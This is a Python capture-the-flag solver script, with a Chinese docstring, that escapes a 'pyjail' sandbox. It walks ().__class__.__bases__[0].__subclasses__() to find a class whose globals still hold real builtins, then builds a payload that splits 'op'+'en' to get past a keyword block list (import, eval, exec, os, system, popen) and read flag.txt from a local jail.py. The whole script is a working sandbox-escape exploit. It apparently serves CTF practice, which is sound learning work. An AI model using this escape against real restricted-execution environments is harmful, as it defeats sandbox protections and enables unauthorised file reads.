#!/usr/bin/env python3
"""pyjail 逃逸：__builtins__ 被清空、open/os/system 入黑名單。走物件圖
().__class__.__bases__[0].__subclasses__() 找回帶真實 __builtins__ 的 class，
以字串切割 'op'+'en' 繞過字面過濾後讀檔。逆向者先離線算出 gadget 子類別索引。"""
import subprocess
subs=().__class__.__bases__[0].__subclasses__()
idx=None
for i,c in enumerate(subs):
    b=getattr(c.__init__,"__globals__",{}).get("__builtins__",{})
    d=b if isinstance(b,dict) else getattr(b,"__dict__",{})
    if "open" in d: idx=i; break
assert idx is not None
print("[*] gadget 子類別索引 =",idx,"→",subs[idx].__name__)
payload=("().__class__.__bases__[0].__subclasses__()[%d]"
         ".__init__.__globals__['__builtins__']['op'+'en']('flag.txt').read()" % idx)
for bad in ["import","eval","exec","os","system","subprocess","open","popen"]:
    assert bad not in payload.lower(), "payload 誤觸: "+bad
out=subprocess.run(["python3","jail.py"],input=payload+"\n",capture_output=True,text=True).stdout.strip()
print("[*] jail 回傳 =",out)
import sys; sys.exit(0 if "FLAG{" in out else 1)
